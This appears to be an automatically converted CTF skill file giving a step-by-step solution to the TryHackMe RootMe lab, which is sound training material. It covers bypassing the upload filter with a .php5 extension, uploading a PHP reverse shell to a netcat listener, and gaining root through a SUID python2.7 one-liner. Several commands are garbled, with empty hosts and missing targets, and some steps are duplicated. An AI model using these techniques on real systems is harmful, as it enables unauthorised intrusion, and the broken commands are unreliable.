---
id: challenge-rootme-526e67
name: RootMe
description: Start the machine from the TryHackMe room page and connect via VPN or AttackBox. No answer required.
category: web
triggers: [rootme, file_upload, tryhackme]
tools: [nmap, gobuster, burpsuite, curl, netcat, python, file]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: elyasuuuuu-write-up-7e9b30cefa1b
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# RootMe

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `elyasuuuuu-write-up-7e9b30cefa1b.json` (`TECH-210E778D7E2B31A0`)
**Source validation:** `imported`

## When to use

- RootMe
- file_upload
- TryHackMe

## Steps

### 1. Nmap

Nmap with version detection and default scripts identifies open ports and service versions: Typical results: Port 80 is the primary foothold; SSH is not the intended initial access vector.

```bash
nmap -sC -sV
```

**Expected:** 22/tcp open ssh OpenSSH 7.6p1 Ubuntu 80/tcp open http Apache httpd 2.4.29 ((Ubuntu))

### 2. Apache version — read it from YOUR machine

Do not guess from write-ups. The version can differ between deployments. Run: Or read the HTTP Server header: Example output: Submit only the version number from your scan (e.g. 2.4.41 or 2.4.29 depending on deployment).

```bash
nmap -sV -p 80
```

**Expected:** Server: Apache/2.4.41 (Ubuntu)

### 3. Apache version — read it from YOUR machine (command 2)

Do not guess from write-ups. The version can differ between deployments. Run: Or read the HTTP Server header: Example output: Submit only the version number from your scan (e.g. 2.4.41 or 2.4.29 depending on deployment).

```bash
curl -sI http:/// | grep -i server
```

**Expected:** Server: Apache/2.4.41 (Ubuntu)

### 4. Directory discovery — Gobuster

Gobuster brute-forces hidden paths on the web root: Notable findings:

```bash
gobuster dir -u http:/// -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

### 5. Upload filter bypass

The form at /panel/ blocks plain .php uploads. The server validates file extensions — alternate PHP handlers still parsed by Apache are accepted. Common working extensions: .php5, .phtml, .php3 Other bypass attempts if extension change alone fails: Burp Suite: change Content-Type to image/png (may not work if only extension is checked)

```bash
cp /usr/share/webshells/php/php-reverse-shell.php shell.php5
# Edit $ip and $port (LHOST / LPORT)
```

### 6. Reverse shell

Start a listener: Upload via /panel/, then browse the uploaded file: Shell connects as www-data.

```bash
nc -lvnp 1234
```

### 7. Reverse shell (command 2)

Start a listener: Upload via /panel/, then browse the uploaded file: Shell connects as www-data. Documented artifact: http:///uploads/shell.php5

### 8. User flag

Submit on TryHackMe (Task 3).

```bash
find / -name user.txt 2>/dev/null
cat /var/www/user.txt
```

### 9. SUID enumeration

Search for binaries owned by root with the SUID bit set: Most results are standard system binaries. The unusual entry is /usr/bin/python2.7 (or /usr/bin/python on older instances) — a scripting interpreter should not normally be SUID.

```bash
find / -user root -perm /4000 2>/dev/null
```

### 10. Exploit via GTFOBins

Reference: GTFOBins — python (SUID) (Use python instead of python2.7 if that is what your SUID enumeration shows.)* Verify effective root:

```bash
/usr/bin/python2.7 -c 'import os; os.execl("/bin/sh", "sh", "-p")'
```

**Expected:** shows.

### 11. Exploit via GTFOBins (command 2)

Reference: GTFOBins — python (SUID) (Use python instead of python2.7 if that is what your SUID enumeration shows.)* Verify effective root:

```bash
id
# euid=0(root)
```

**Expected:** shows.

### 12. Root flag

Submit on TryHackMe (Task 4).

```bash
find / -name root.txt 2>/dev/null
cat /root/root.txt
```

## Placeholders to review

`LHOST`, `LPORT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
